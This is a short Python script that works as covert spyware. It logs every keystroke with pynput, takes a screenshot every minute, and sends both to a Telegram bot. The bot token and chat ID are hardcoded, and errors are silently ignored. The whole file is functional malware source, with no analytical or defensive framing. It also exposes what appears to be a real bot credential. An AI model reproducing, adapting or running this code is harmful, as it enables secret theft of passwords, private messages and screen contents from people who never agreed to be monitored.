import os
import time
import pyautogui
import requests
from datetime import datetime
from pynput import keyboard
import threading
TOKEN = "8450488496:AAETkhchS4X7veY0hdoSzr9T89PQB-uU4UY"
CHAT_ID = "1649307889"

captured_text = ""

def on_press(key):
    global captured_text
    try:
        captured_text += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            captured_text += " "
        elif key == keyboard.Key.enter:
            captured_text += "\n[ENTER]\n"
        elif key == keyboard.Key.backspace:
            captured_text += "[<-]"
        else:
            captured_text += f" [{str(key).replace('Key.', '')}] "
def start_keylogger():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

def send_data(image_path, text_to_send):
    url = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"
    try:
        with open(image_path, 'rb') as photo:
            if len(text_to_send) > 1000:
                text_to_send = text_to_send[-1000:]
            
            caption_text = f"⏰ Saat: {datetime.now().strftime('%H:%M:%S')}\n\n⌨️ Yazılanlar:\n{text_to_send}"
            
            payload = {'chat_id': CHAT_ID, 'caption': caption_text}
            requests.post(url, files={'photo': photo}, data=payload)
    except:
        pass

def main():
    global captured_text
    
    threading.Thread(target=start_keylogger, daemon=True).start()
    
    requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                  data={'chat_id': CHAT_ID, 'text': "🚀 Monitorinq + Keylogger Aktivdir!"})

    while True:
        try:
            filename = "temp_view.jpg"
            screenshot = pyautogui.screenshot()
            screenshot.convert('RGB').save(filename, "JPEG", quality=70)
            
            send_data(filename, captured_text)
            captured_text = ""
            
            if os.path.exists(filename):
                os.remove(filename)
                
        except Exception:
            time.sleep(10)
            continue
            
        time.sleep(60)

if __name__ == '__main__':
    main()
